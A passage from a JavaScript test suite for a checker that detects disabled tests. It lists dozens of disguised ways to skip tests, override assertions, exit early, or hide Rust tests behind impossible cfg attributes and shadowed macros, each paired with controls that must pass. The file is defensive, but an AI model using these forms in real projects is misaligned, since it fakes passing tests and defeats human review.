  // literal array — with their direct kin, every
  // form on the skip/todo/assert/process paths
  // alike (the todo tail rides the skip forms
  // below and the logic.test.js mutations).
  const round33TagForms = [
    [(t) => '((s,...v)=>v[0])`${' + t + '}`', false],
    [(t) => '({m(s,...v){return v[0]}}).m`${' +
      t + '}`', false],
    [(t) => 'class C{static m(s,...v)' +
      '{return v[0]}} C.m`${' + t + '}`', false],
    [(t) => '(class{static m(s,...v)' +
      '{return v[0]}}).m`${' + t + '}`', false],
    [(t) => 'class C{m(s,...v){return v[0]}} ' +
      'new C().m`${' + t + '}`', false],
    [(t) => '((s,v)=>v)`${' + t + '}`', false],
    [(t) => '((s,...v)=>v[1])`${1}${' + t + '}`',
      false],
    [(t) => '(function(s,...v){return v[0]})`${' +
      t + '}`', false],
    [(t) => '(function(s){return arguments[1]})' +
      '`${' + t + '}`', false],
    [(t) => '({m(s){return arguments[1]}}).m`${' +
      t + '}`', false],
    [(t) => '((s,...[v])=>v)`${' + t + '}`', false],
    [(t) => '((s,...v)=>v.at(0))`${' + t + '}`',
      false],
    [(t) => '((s,...v)=>v.at(-1))`${1}${' + t +
      '}`', false],
    [(t) => "((s,...v)=>v['0'])`${" + t + '}`',
      false],
    [(t) => '((s,...v)=>{0;return v[0]})`${' + t +
      '}`', false],
    [(t) => '({m(s,...v){0;return v[0]}}).m`${' +
      t + '}`', false],
    [(t) => '({m(s,...v){return v[0]},' +
      'n(){return this.m`${' + t + '}`}}).n()',
      false],
    [(t) => '({__proto__:{m(s,...v)' +
      '{return v[0]}},n(){return super.m`${' + t +
      '}`}}).n()', false],
    [(t) => 'class C{static #m(s,...v)' +
      '{return v[0]} static n(){return C.#m`${' +
      t + '}`}} C.n()', false],
    [(t) => 'class C{#m(s,...v){return v[0]} ' +
      'n(){return this.#m`${' + t +
      '}`}} new C().n()', false],
    [(t) => 'Object.assign({},{m(s,...v)' +
      '{return v[0]}}).m`${' + t + '}`', false],
    [(t) => "({['m'](s,...v){return v[0]}}).m`${" +
      t + '}`', false],
    [(t) => "({m(s,...v){return v[0]}})['m']`${" +
      t + '}`', false],
    [(t) => '({get m(){return (s,...v)=>v[0]}})' +
      '.m`${' + t + '}`', false],
    [(t) => '({m:(s,...v)=>v[0]}).m`${' + t + '}`',
      false],
    [(t) => 'class C{static m=(s,...v)=>v[0]} ' +
      'C.m`${' + t + '}`', false],
    [(t) => 'class C{m=(s,...v)=>v[0]} ' +
      'new C().m`${' + t + '}`', false],
    [(t) => 'class C{static get m()' +
      '{return (s,...v)=>v[0]}} C.m`${' + t + '}`',
      false],
    [(t) => '[(s,...v)=>v[0]][0]`${' + t + '}`',
      false],
    [(t) => '(((s,...v)=>v[0]))`${' + t + '}`',
      false],
    [(t) => '((s,...v)=>v[0]).bind(null)`${' + t +
      '}`', false],
    [(t) => '({m(s,...v){return v[0]}})' +
      '.m.bind(null)`${' + t + '}`', false],
    [(t) => '((s,...v)=>v[1]).bind(null,1)`${' +
      t + '}`', false],
    [(t) => '((s,...v)=>v[0]) /*c*/ `${' + t +
      '}`', false],
    [(t) => '(await (async(s,...v)=>v[0])`${' + t +
      '}`)', true],
    [(t) => '(await ({async m(s,...v)' +
      '{return v[0]}}).m`${' + t + '}`)', true],
    [(t) => '((s,...v)=>v[0])(0,' + t + ')', false],
    [(t) => '((s,...v)=>v[0]).call(null,0,' + t +
      ')', false],
    [(t) => '((s,...v)=>v[0]).apply(null,[0,' +
      t + '])', false],
    [(t) => '((s,...v)=>v[0])(...[0,' + t + '])',
      false]
  ];
  const round33ProtoForms = [
    (t) => 'Array.prototype.at.call([' + t + '],0)',
    (t) => 'Array.prototype.slice.call([' + t +
      '])[0]',
    (t) => 'Array.prototype.at.apply([' + t +
      '],[0])',
    (t) => 'Array.prototype.at.bind([' + t +
      '])(0)',
    (t) => 'Array.prototype.at.bind([' + t +
      '],0)()',
    (t) => 'Array.prototype.at.bind([' + t +
      ']).call(null,0)',
    (t) => 'Array.prototype.at.bind([' + t +
      ']).apply(null,[0])',
    (t) => "Array.prototype['at'].call([" + t +
      '],0)',
    (t) => "Array['prototype'].at.call([" + t +
      '],0)',
    (t) => "Array.prototype['at']['call']([" + t +
      '],0)',
    (t) => 'Array.prototype.at?.call([' + t +
      '],0)',
    (t) => 'globalThis.Array.prototype.at.call([' +
      t + '],0)',
    (t) => 'global.Array.prototype.at.call([' + t +
      '],0)',
    (t) => '(Array.prototype.at).call([' + t +
      '],0)',
    (t) => '[].at.call([' + t + '],0)',
    (t) => '[1].slice.call([' + t + '])[0]',
    (t) => 'Array.prototype.pop.call([' + t + '])',
    (t) => 'Array.prototype.shift.call([' + t +
      '])',
    (t) => 'Array.prototype.concat.call([' + t +
      '])[0]',
    (t) => 'Array.prototype.concat.call([],[' + t +
      '])[0]',
    (t) => 'Array.prototype.flat.call([[' + t +
      ']])[0]',
    (t) => 'Array.prototype.reverse.call([foo,' +
      t + '])[0]',
    (t) => 'Array.prototype.toReversed.call' +
      '([foo,' + t + '])[0]',
    (t) => 'Array.prototype.splice.call([' + t +
      '],0)[0]',
    (t) => 'Array.prototype.toSpliced.call([' + t +
      '],0,0)[0]',
    (t) => 'Array.prototype.sort.call([' + t +
      '])[0]',
    (t) => 'Array.prototype.toSorted.call([' + t +
      '])[0]',
    (t) => 'Array.prototype.copyWithin.call' +
      '([foo,' + t + '],0,1)[0]',
    (t) => 'Array.prototype.with.call([foo],0,' +
      t + ')[0]',
    (t) => 'Array.prototype.fill.call([foo],' + t +
      ')[0]',
    (t) => 'Array.prototype.values.call([' + t +
      ']).next().value',
    (t) => 'Array.prototype.entries.call([' + t +
      ']).next().value[1]',
    (t) => 'Array.prototype.at.call({0:' + t +
      ',length:1},0)',
    (t) => 'Array.prototype.slice.call({0:' + t +
      ',length:1})[0]',
    (t) => 'Array.prototype.at.call([' + t +
      '],-1)',
    (t) => 'Array.prototype.at.call([' + t +
      '],...[0])',
    (t) => 'Array.prototype.at.apply([' + t +
      '],{0:0,length:1})',
    (t) => 'Array.prototype.at.bind([' + t +
      '])`x`',
    (t) => 'Array.prototype.slice.bind([' + t +
      '])`x`[0]',
    (t) => 'Array.prototype.at.call.call' +
      '(Array.prototype.at,[' + t + '],0)',
    (t) => 'Array.prototype.at.apply.call' +
      '(Array.prototype.at,[' + t + '],[0])',
    (t) => 'Array.prototype.at.bind.call' +
      '(Array.prototype.at,[' + t + '],0)()',
    (t) => '({get at(){return ' +
      'Array.prototype.at}}).at.call([' + t +
      '],0)',
    (t) => '({m:Array.prototype.at}).m.call([' +
      t + '],0)',
    (t) => 'Array.prototype.at.call(Array.of(' +
      t + '),0)',
    (t) => 'Array.prototype.at.call' +
      '(Array.from([' + t + ']),0)',
    (t) => 'Object.getPrototypeOf([]).at.call([' +
      t + '],0)',
    (t) => '[].__proto__.at.call([' + t + '],0)'
  ];
  for (const [form, isAsync] of round33TagForms) {
    for (const [target, tail] of [
      ['test', ".skip('a', () => {});"],
      ['test', ".todo('a');"],
      ['assert', '.ok = () => {};'],
      ['process', '.exit(0);']
    ]) {
      const body = form(target) + tail;
      const bad = isAsync
        ? '(async()=>{ ' + body + ' })();' : body;
      assert.ok(
        jsDisableProblems('x.test.js', bad).length > 0,
        'round-33 tag disabling spelling must ' +
          'fail: ' + bad);
    }
  }
  for (const form of round33ProtoForms) {
    for (const [target, tail] of [
      ['test', ".skip('a', () => {});"],
      ['test', ".todo('a');"],
      ['assert', '.ok = () => {};'],
      ['process', '.exit(0);']
    ]) {
      const bad = form(target) + tail;
      assert.ok(
        jsDisableProblems('x.test.js', bad).length > 0,
        'round-33 prototype disabling spelling ' +
          'must fail: ' + bad);
    }
  }
  // Round-33 controls: a foo twin of every form,
  // a tag returning another value or prose, the
  // rest array itself, a plain parameter's own
  // property, an unawaited async tag, a bind
  // shifting the selection onto the strings
  // array, a literal/missing selection, and the
  // documented dataflow bound (Object.values/
  // entries, callback extraction in both
  // spellings, a variable carrier, a shadowed
  // Array) stay green.
  for (const [form] of round33TagForms) {
    const good = '(async()=>{ ' + form('foo') +
      '.bar(); })(); assert.ok(foo);';
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-33 tag foo twin must pass: ' + good);
  }
  for (const form of round33ProtoForms) {
    const good = form('foo') +
      '.bar(); assert.ok(foo);';
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-33 prototype foo twin must pass: ' +
        good);
  }
  for (const good of [
    '((s,...v)=>foo)`${test}`.bar(); ' +
      'assert.ok(foo);',
    '((s,...v)=>v[0])`prose`.bar(); ' +
      'assert.ok(foo);',
    "const s33 = `t.skip('x')`; assert.ok(s33);",
    '((s,...v)=>v)`${test}`.bar(); ' +
      'assert.ok(foo);',
    '((s,v)=>v[0])`${test}`.bar(); ' +
      'assert.ok(foo);',
    '((x)=>x)`${test}`.bar(); assert.ok(foo);',
    '(async(s,...v)=>v[0])`${test}`.bar(); ' +
      'assert.ok(foo);',
    '((s,...v)=>v[0]).bind(null,1)`${test}`' +
      '.bar(); assert.ok(foo);',
    '((s,...v)=>v[1])`${foo}`.bar(); ' +
      'assert.ok(foo);',
    'Object.values([test])[0]' +
      ".skip('a',()=>{});",
    'Object.entries([test])[0][1]' +
      ".skip('a',()=>{});",
    'Object.values({m:(s,...v)=>v[0]})[0]' +
      '`${test}`.skip(\'a\',()=>{});',
    "[test].map(x=>x)[0].skip('a',()=>{});",
    '[(s,...v)=>v[0]].map(x=>x)[0]' +
      '`${test}`.skip(\'a\',()=>{});',
    'Array.prototype.map.call([test],x=>x)[0]' +
      ".skip('a',()=>{});",
    'Array.prototype.filter.call([test],' +
      "x=>true)[0].skip('a',()=>{});",
    'Array.prototype.find.call([test],' +
      "x=>true).skip('a',()=>{});",
    "Array.prototype.at.call(foo,0).skip('a',()=>{});",
    'const carrier33 = [test]; ' +
      'Array.prototype.at.call(carrier33,0)' +
      ".skip('a',()=>{});",
    'const Array = foo; ' +
      'Array.prototype.at.call([test],0)' +
      ".skip('a',()=>{});",
    "Array.prototype.at.call([0,test],0).skip('a',()=>{});",
    'Array.prototype.keys.call([test])' +
      ".next().value.skip('a',()=>{});",
    '[].slice()[0].skip(\'a\',()=>{});',
    "const table33 = { Function: ['call'] }; " +
      'assert.ok(table33);'
  ]) {
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-33 control must pass: ' + good);
  }
  for (const bad of [
    "Function('return 1')();",
    'const F33 = Function; F33();',
    'const { Function: F33 } = globalThis; F33();',
    'const o33 = { Function: Function }; ' +
      'assert.ok(o33);'
  ]) {
    assert.ok(
      jsDisableProblems('x.test.js', bad).length > 0,
      'round-33 Function spelling must fail: ' +
        bad);
  }
  // Round-33 end-to-end: the audit's mutations on
  // the real tests/logic.test.js text are caught
  // on every path, and its clean text plus
  // prose/foo/dataflow appendages stay green.
  assert.deepEqual(
    jsDisableProblems('logic.test.js', logicSource),
    [], 'clean logic.test.js must pass (round-33)');
  for (const mutation of [
    "((s,...v)=>v[0])`${test}`.skip('a',()=>{});",
    "({m(s,...v){return v[0]}}).m`${test}`.skip('a',()=>{});",
    'class C{static m(s,...v){return v[0]}} ' +
      "C.m`${test}`.skip('a',()=>{});",
    "((s,v)=>v)`${test}`.skip('a',()=>{});",
    "((s,...v)=>v[1])`${1}${test}`.skip('a',()=>{});",
    "((s,...v)=>v[0])`${test}`.todo('a');",
    '((s,...v)=>v[0])`${assert}`.ok=()=>{};',
    '((s,...v)=>v[0])`${process}`.exit(0);',
    "Array.prototype.at.call([test],0).skip('a',()=>{});",
    'Array.prototype.slice.call([test])[0]' +
      ".skip('a',()=>{});",
    "Array.prototype.at.call([test],0).todo('a');",
    'Array.prototype.at.call([assert],0).ok=()=>{};',
    'Array.prototype.slice.call([process])[0]' +
      '.exit(0);',
    "Array.prototype.pop.call([test]).skip('a',()=>{});",
    'Array.prototype.concat.call([],[test])[0]' +
      ".skip('a',()=>{});"
  ]) {
    assert.ok(jsDisableProblems('logic.test.js',
      logicSource + '\n' + mutation).length > 0,
      'round-33 logic.test.js mutation must ' +
        'fail: ' + mutation);
    // The floor is no wall for these spellings
    // (the audit's []): the disable gate above is
    // the catcher, exactly as recorded.
    assert.deepEqual(floorProblems('logic.test.js',
      logicSource + '\n' + mutation), [],
      'round-33 floor stays [] on: ' + mutation);
  }
  assert.deepEqual(jsDisableProblems('logic.test.js',
    logicSource + '\n' +
    "const s33 = `t.skip('x')`;\n" +
    '((s,...v)=>v[0])`${foo}`.bar();\n' +
    'Array.prototype.at.call([foo],0).bar();\n' +
    "Object.values([test])[0].skip('a',()=>{});\n" +
    "[test].map(x=>x)[0].skip('a',()=>{});\n" +
    'assert.ok(s33 && foo);'), [],
    'round-33 logic.test.js controls must pass');


  // Round-34: selecting the interpolation inside
  // the tag body by a non-index form passed every
  // path while the direct rest reader judged the
  // same selection. Every form below is caught on
  // skip/todo/assert/process, its foo twin stays
  // green, and the documented dataflow bound
  // (alias through a variable, Proxy,
  // Object.values, callback extraction) is
  // unchanged.
  const round34TagForms = [
    [(t) => '((s,...v)=>v.pop())`${' + t + '}`', false],
    [(t) => '((s,...v)=>v.shift())`${' + t + '}`',
      false],
    [(t) => '((s,...v)=>v.slice()[0])`${' + t + '}`',
      false],
    [(t) => '((s,...v)=>v.concat()[0])`${' + t + '}`',
      false],
    [(t) => '((s,...v)=>Array.prototype.at' +
      '.call(v,0))`${' + t + '}`', false],
    [(t) => '((s,...v)=>v[0]??foo)`${' + t + '}`',
      false],
    [(t) => '((s,...v)=>true?v[0]:foo)`${' + t + '}`',
      false],
    [(t) => '((s,...v)=>{const [x]=v;return x})' +
      '`${' + t + '}`', false],
    [(t) => '((s,...v)=>Object(v[0]))`${' + t + '}`',
      false],
    [(t) => '((s,...v)=>v[0].valueOf())`${' + t +
      '}`', false],
    // Immediate sisters and compositions.
    [(t) => '((s,...v)=>v[0]||foo)`${' + t + '}`',
      false],
    [(t) => '((s,...v)=>false?foo:v[0])`${' + t +
      '}`', false],
    [(t) => '((s,...v)=>Object(v.pop()))`${' + t +
      '}`', false],
    [(t) => '((s,...v)=>v.pop().valueOf())`${' + t +
      '}`', false],
    [(t) => '({m(s,...v){const [x]=v;return x}})' +
      '.m`${' + t + '}`', false],
    [(t) => 'class C{static m(s,...v)' +
      '{return v.pop()}} C.m`${' + t + '}`', false],
    [(t) => '(function(s,...v){return v[0]??foo})' +
      '`${' + t + '}`', false],
    [(t) => '((s,v)=>v??foo)`${' + t + '}`', false],
    [(t) => '((s,v)=>Object(v))`${' + t + '}`', false],
    [(t) => '((s,v)=>true?v:foo)`${' + t + '}`',
      false],
    [(t) => '((...a)=>a.pop())(' + t + ')', false],
    [(t) => '((...a)=>a[0]??foo)(' + t + ')', false],
    [(t) => '((x)=>Object(x))(' + t + ')', false],
    [(t) => '(function(s){const [,x]=arguments;' +
      'return x})`${' + t + '}`', false],
    [(t) => '((s,...v)=>v.slice(1)[0])`${1}${' + t +
      '}`', false],
    [(t) => '((s,...v)=>v.reverse()[0])`${1}${' + t +
      '}`', false],
    [(t) => '((s,...v)=>[...v][0])`${' + t + '}`',
      false],
    [(t) => '((s,...v)=>Array.prototype.pop' +
      '.call(v))`${' + t + '}`', false],
    [(t) => '((s,...v)=>Array.prototype.slice' +
      '.call(v)[0])`${' + t + '}`', false],
    [(t) => '(await (async(s,...v)=>' +
      '{const [x]=v;return x})`${' + t + '}`)', true]
  ];
  let round34Mutations = 0;
  for (const [form, isAsync] of round34TagForms) {
    for (const [target, tail] of [
      ['test', ".skip('a', () => {});"],
      ['test', ".todo('a');"],
      ['assert', '.ok = () => {};'],
      ['process', '.exit(0);']
    ]) {
      const body = form(target) + tail;
      const bad = isAsync
        ? '(async()=>{ ' + body + ' })();' : body;
      round34Mutations++;
      assert.ok(
        jsDisableProblems('x.test.js', bad).length > 0,
        'round-34 tag-body disabling spelling ' +
          'must fail: ' + bad);
    }
  }
  let round34Controls = 0;
  for (const [form] of round34TagForms) {
    const good = '(async()=>{ ' + form('foo') +
      '.bar(); })(); assert.ok(foo);';
    round34Controls++;
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-34 tag-body foo twin must pass: ' +
        good);
  }
  for (const good of [
    '((s,...v)=>v)`${test}`.bar(); ' +
      'assert.ok(foo);',
    '((s,v)=>v[0])`${test}`.bar(); ' +
      'assert.ok(foo);',
    '((s,...v)=>v[1])`${foo}`.bar(); ' +
      'assert.ok(foo);',
    '((s,...v)=>false?v[0]:foo)`${test}`.bar(); ' +
      'assert.ok(foo);',
    '((s,...v)=>v[0]??test)`${foo}`.bar(); ' +
      'assert.ok(foo);',
    'const carrier34 = [test]; ' +
      '((s,...v)=>v.pop())`${carrier34[0]}`' +
      ".skip('a',()=>{});",
    'const tag34 = (s,...v)=>v.pop(); ' +
      "tag34`${test}`.skip('a',()=>{});",
    "Object.values([test])[0].skip('a',()=>{});",
    "[test].map(x=>x)[0].skip('a',()=>{});",
    'const o34 = new Proxy(' +
      '{m:(s,...v)=>v.pop()},{}); ' +
      "o34.m`${test}`.skip('a',()=>{});",
    'const Object = foo; ' +
      '((s,...v)=>Object(v[0]))`${test}`.bar(); ' +
      'assert.ok(foo);'
  ]) {
    round34Controls++;
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-34 control must pass: ' + good);
  }
  assert.ok(round34Mutations >= 120 &&
    round34Controls >= 40,
    'round-34 mutation/control count drifted: ' +
      round34Mutations + '/' + round34Controls);
  // Round-34 end-to-end on the real logic.test.js
  // text, appended exactly as the audit mutated
  // it, with foo/dataflow appendages green.
  for (const mutation of [
    "((s,...v)=>v.pop())`${test}`.skip('a',()=>{});",
    "((s,...v)=>v.shift())`${test}`.skip('a',()=>{});",
    '((s,...v)=>v.slice()[0])`${test}`' +
      ".skip('a',()=>{});",
    '((s,...v)=>v.concat()[0])`${test}`' +
      ".skip('a',()=>{});",
    '((s,...v)=>Array.prototype.at.call(v,0))' +
      "`${test}`.skip('a',()=>{});",
    "((s,...v)=>v[0]??foo)`${test}`.skip('a',()=>{});",
    '((s,...v)=>true?v[0]:foo)`${test}`' +
      ".skip('a',()=>{});",
    '((s,...v)=>{const [x]=v;return x})`${test}`' +
      ".skip('a',()=>{});",
    "((s,...v)=>Object(v[0]))`${test}`.skip('a',()=>{});",
    '((s,...v)=>v[0].valueOf())`${test}`' +
      ".skip('a',()=>{});",
    "((s,...v)=>v.pop())`${test}`.todo('a');",
    '((s,...v)=>v.pop())`${assert}`.ok=()=>{};',
    '((s,...v)=>v[0]??foo)`${assert}`.ok=()=>{};',
    '((s,...v)=>Object(v[0]))`${assert}`.ok=()=>{};',
    '((s,...v)=>v.pop())`${process}`.exit(0);',
    '((s,...v)=>v[0]??foo)`${process}`.exit(0);',
    '((s,...v)=>Object(v[0]))`${process}`.exit(0);'
  ]) {
    assert.ok(jsDisableProblems('logic.test.js',
      logicSource + '\n' + mutation).length > 0,
      'round-34 logic.test.js mutation must ' +
        'fail: ' + mutation);
    assert.deepEqual(floorProblems('logic.test.js',
      logicSource + '\n' + mutation), [],
      'round-34 floor stays [] on: ' + mutation);
  }
  assert.deepEqual(jsDisableProblems('logic.test.js',
    logicSource + '\n' +
    '((s,...v)=>v.pop())`${foo}`.bar();\n' +
    '((s,...v)=>v[0]??foo)`${foo}`.bar();\n' +
    '((s,...v)=>{const [x]=v;return x})' +
    '`${foo}`.bar();\n' +
    "Object.values([test])[0].skip('a',()=>{});\n" +
    "[test].map(x=>x)[0].skip('a',()=>{});\n" +
    'assert.ok(foo);'), [],
    'round-34 logic.test.js controls must pass');

  // A real skip after a quote-bearing regex is still seen
  // (the lexer must not let the regex swallow the code).
  assert.ok(jsDisableProblems('x.test.js',
    "const re = /'/;\ntest.skip('x', () => {});").length > 0,
    'skip after regex literal must fail');

  assert.deepEqual(rustDisableProblems('x.rs',
    '#[test]\nfn x() { assert!(true); }'), [],
    'plain Rust test must pass');
  for (const bad of [
    '#[test]\n#[ignore]\nfn x() {}',
    '#[ignore = "later"]\n#[test]\nfn x() {}',
    '#[cfg_attr(test, ignore)]\nfn x() {}',
    '#[cfg(any())]\nfn x() {}',
    // Round-13 متوسط CI 7 equivalents.
    '#[cfg( any() )]\n#[test]\nfn x() {}',
    '#[cfg(\n  any(\n  )\n)]\nfn x() {}',
    '#[cfg(not(all()))]\n#[test]\nfn x() {}',
    '#[cfg(any(any()))]\nfn x() {}',
    '#[cfg(feature = "never")]\n#[test]\nfn x() {}',
    '#[test]\n#[cfg(feature="never")]\nfn x() {}',
    '#[cfg(feature = "never")]\nmod tests { #[test] fn x() {} }',
    '#[cfg_attr(feature = "never", test)]\nfn x() {}',
    '#[cfg_attr(any(), ignore)]\n#[test]\nfn x() {}',
    // Round-14 متوسط CI 8 equivalents.
    '#[cfg(all(test, target_os = "never"))]\n' +
      'mod tests { #[test] fn x() {} }',
    '#[cfg(target_os = "never")]\n#[test]\nfn x() {}',
    '#[cfg(never)]\n#[test]\nfn x() {}',
    '#[cfg(all(test, never))]\nmod tests {}',
    '#[cfg(all(windows, unix))]\n#[test]\nfn x() {}',
    '#[cfg(all(test, not(test)))]\nmod tests {}',
    '#[cfg(all(target_os = "linux", ' +
      'target_os = "macos"))]\n#[test]\nfn x() {}',
    '#[cfg(not(any(test, not(test))))]\nfn x() {}',
    '#[cfg(target_arch = "never")]\n#[test]\nfn x() {}',
    '#[cfg(some_future_predicate)]\nfn x() {}',
    '#[cfg_attr(target_os = "never", test)]\nfn x() {}',
    '#[cfg_attr(all(windows, unix), ignore)]\n' +
      '#[test]\nfn x() {}',
    // Round-15 متوسط CI 5: allowed cfg, impossible in CI.
    '#[cfg(all(test, target_os = "android"))]\n' +
      'mod tests { #[test] fn x() {} }',
    '#[cfg(not(debug_assertions))]\n' +
      'mod tests { #[test] fn x() {} }',
    '#[cfg(all(test, panic = "abort"))]\n' +
      'mod tests { #[test] fn x() {} }',
    '#[cfg(all(test, target_pointer_width = "32"))]\n' +
      'mod tests { #[test] fn x() {} }',
    '#[cfg(all(test, target_endian = "big"))]\n' +
      'mod tests { #[test] fn x() {} }',
    '#[cfg(all(test, target_env = "musl"))]\n' +
      'mod tests { #[test] fn x() {} }',
    '#[cfg(target_os = "android")]\n#[test]\nfn x() {}',
    '#[cfg(not(debug_assertions))]\n#[test]\nfn x() {}',
    'mod tests { #[cfg(not(debug_assertions))] ' +
      '#[test] fn x() {} }',
    '#[cfg_attr(target_os = "android", test)]\nfn x() {}',
    '#[cfg_attr(not(debug_assertions), test)]\nfn x() {}',
    '#[cfg(all(test, target_os = "freebsd"))]\nfn helper() {}',
    // Round-16 متوسط CI 1: impossible cfg over a renamed
    // or wrapped test module — containment, not the name.
    '#[cfg(target_os = "android")]\n' +
      'mod checks { #[test] fn x() {} }',
    '#[cfg(not(test))]\nmod checks { #[test] fn x() {} }',
    '#[cfg(not(debug_assertions))]\n' +
      'mod checks { #[test] fn x() {} }',
    '#[cfg(panic = "abort")]\n' +
      'mod checks { #[test] fn x() {} }',
    '#[cfg(not(any(windows, unix)))]\n' +
      'mod checks { #[test] fn x() {} }',
    '#[cfg(target_os = "android")]\n' +
      'mod inner { #[cfg(test)] mod tests { ' +
      '#[test] fn x() {} } }',
    '#[cfg_attr(all(), cfg(target_os = "android"))]\n' +
      'mod tests { #[test] fn x() {} }',
    '#[cfg_attr(all(), cfg(target_os = "android"))]\n' +
      'mod checks { #[test] fn x() {} }',
    '#[cfg_attr(target_os = "android", cfg(test))]\n' +
      'mod checks { #[test] fn x() {} }',
    // Round-17 بسيط CI: impossible cfg over an external
    // mod whose file carries floored tests.
    '#[cfg(not(test))]\nmod cache;',
    '#[cfg(target_os = "android")]\nmod cache;',
    '#[cfg_attr(all(), cfg(target_os = "android"))]\n' +
      'mod cache;',
    '#[cfg(not(test))]\npub mod desktop;',
    '#[cfg(not(debug_assertions))]\nmod aladhan;',
    // Round-18 بسيط 3: the same external floored file
    // reached by #[path] under another name, and by a
    // raw-identifier spelling of its own name.
    '#[cfg(not(test))] #[path = "cache.rs"] mod c;',
    '#[cfg(not(test))] mod r#cache;',
    // Round-20 متوسط: path inside cfg_attr, escaped
    // path values, nested cfg_attr in its three named
    // shapes, include! of the floored file inside a
    // module / under cfg, and assert-shadowing macros
    // (each verified with rustc --test by the fronts).
    '#[cfg_attr(all(), path = "cache.rs")] ' +
      '#[cfg(not(test))] mod c;',
    '#[cfg(not(test))] #[path = "cache\\u{2e}rs"] mod c;',
    '#[cfg(not(test))] #[path = "cach\\x65.rs"] mod c;',
    '#[cfg(not(test))] #[path = "cach\\u{65}.rs"] mod c;',
    '#[cfg_attr(all(), cfg_attr(all(), ' +
      'cfg(target_os = "android")))] ' +
      'mod tests { #[test] fn x() {} }',
    '#[cfg_attr(all(), cfg_attr(all(), cfg(not(test))))] ' +
      'mod cache;',
    '#[cfg_attr(all(), ' +
      'cfg_attr(target_os = "android", test))] fn x() {}',
    '#[cfg_attr(all(), cfg_attr(all(), ignore))] ' +
      '#[test] fn x() {}',
    '#[cfg(not(test))] mod cache { include!("cache.rs"); }',
    '#[cfg(not(test))] mod cache { ' +
      'include!("cache\\u{2e}rs"); }',
    '#[cfg(not(test))] include!("cache.rs");',
    'mod tests { macro_rules! assert { ' +
      '($($t:tt)*) => {} } #[test] fn x() { ' +
      'assert!(false); } }',
    'macro_rules! assert_eq { ($($t:tt)*) => {} }',
    'macro_rules! assert_ne { ($($t:tt)*) => {} }',
    // Round-21 بسيط: panic/unreachable/todo/
    // unimplemented shadowed the same way.
    'mod tests { macro_rules! panic { ' +
      '($($t:tt)*) => {} } #[test] fn x() { ' +
      'panic!("boom"); } }',
    'mod tests { macro_rules! unreachable { ' +
      '($($t:tt)*) => {} } #[test] fn x() { ' +
      'unreachable!(); } }',
    'macro_rules! todo { ($($t:tt)*) => {} }',
    'macro_rules! unimplemented { ($($t:tt)*) => {} }',
    'macro_rules ! panic { ($($t:tt)*) => {} }',
    '#[macro_export]\n' +
      'macro_rules! unreachable { ($($t:tt)*) => {} }'
  ]) {
    assert.ok(rustDisableProblems('x.rs', bad).length > 0,
      'Rust disabling spelling must fail: ' + bad);
  }
  for (const prose of [
    '// #[ignore] would disable this\n#[test]\nfn x() {}',
    'fn x() { let s = "#[ignore]"; }',
    "fn x() { let s = r#\"#[ignore]\"#; }",
    '// #[cfg(any())] and #[cfg(feature = "never")]\n' +
      '#[test]\nfn x() {}',
    '#[cfg(unix)]\n#[test]\nfn x() {}',
    '#[cfg(any(target_os = "linux", target_os = "macos"))]\n' +
      'fn x() {}',
    '#[cfg(not(windows))]\nfn x() {}',
    '#[cfg(test)]\nmod tests { #[test] fn x() {} }',
    '#[cfg(all(test, unix))]\nmod tests { #[test] fn x() {} }',
    '#[cfg(any(windows, target_os = "macos"))]\nfn x() {}',
    '#[cfg(target_arch = "aarch64")]\nfn x() {}',
    '#[cfg(not(any(target_os = "linux", ' +
      'target_os = "macos", windows)))]\nfn x() {}',
    '#[cfg_attr(not(windows), allow(dead_code))]\nfn x() {}',
    // Round-15: production cfg CI never compiles, and
    // test cfg true on a CI platform, stay clean.
    '#[cfg(not(test))]\nfn prod() {}',
    '#[cfg(any(windows, test))]\nfn helper() {}',
    '#[cfg(target_os = "android")]\nfn prod() {}',
    '#[cfg(panic = "abort")]\nfn prod() {}',
    '#[cfg(not(debug_assertions))]\nfn prod() {}',
    '#[cfg_attr(not(debug_assertions), allow(dead_code))]\n' +
      'fn prod() {}',
    '#[cfg(windows)]\n#[test]\nfn x() {}',
    '#[cfg(unix)]\nmod tests { #[test] fn x() {} }',
    '#[cfg(not(windows))]\n#[test]\nfn x() {}',
    'mod tests { #[cfg(windows)] #[test] fn x() {} }',
    // Round-16 controls: real platform cfg over a test
    // module (renamed included) stays accepted, a cfg
    // over a module holding no tests keeps the general
    // model, and the reviewed cfg_attr(not(windows),
    // allow) over a logic module holding tests passes.
    '#[cfg(windows)]\nmod tests { #[test] fn x() {} }',
    '#[cfg(not(windows))]\nmod tests { #[test] fn x() {} }',
    '#[cfg(test)]\nmod checks { #[test] fn x() {} }',
    '#[cfg(any(windows, unix))]\n' +
      'mod checks { #[test] fn x() {} }',
    '#[cfg(target_os = "android")]\n' +
      'mod prod { pub fn x() {} }',
    '#[cfg_attr(not(windows), allow(dead_code))]\n' +
      'mod style_logic { mod tests { #[test] fn x() {} } }',
    // Round-17 controls: CI-satisfiable cfg over an
    // external floored module, cfg over a floor-0 or
    // unlisted external module, and the plain external
    // declaration stay clean.
    '#[cfg(windows)]\nmod cache;',
    '#[cfg(test)]\nmod cache;',
    '#[cfg(not(test))]\nmod main;',
    '#[cfg(not(test))]\nmod prod;',
    'mod cache;',
    // Round-18 controls: the plain #[path] declaration
    // with no cfg, a cfg over a #[path] to a floor-0 or
    // unlisted file, a CI-satisfiable cfg over a
    // #[path] to a floored file, and a raw-identifier
    // floor-0 module stay clean.
    '#[path = "cache.rs"] mod c;',
    '#[cfg(not(test))] #[path = "main.rs"] mod m;',
    '#[cfg(not(test))] #[path = "prod.rs"] mod p;',
    '#[cfg(windows)] #[path = "cache.rs"] mod c;',
    '#[cfg(not(test))] mod r#main;',
    // Round-20 controls: a CI-satisfiable cfg over the
    // floored module (external, cfg_attr-path and
    // include spellings), the plain declarations, a
    // non-.rs include and a floor-0 include under cfg
    // (documented judgement unchanged), nested cfg_attr
    // true on a CI platform, and the reviewed log_line
    // macro stay clean.
    '#[cfg(windows)] ' +
      '#[cfg_attr(all(), path = "cache.rs")] mod c;',
    '#[cfg_attr(all(), path = "cache.rs")] mod c;',
    '#[cfg(windows)] mod cache { include!("cache.rs"); }',
    'mod cache { include!("cache.rs"); }',
    '#[cfg(not(test))] mod checks { ' +
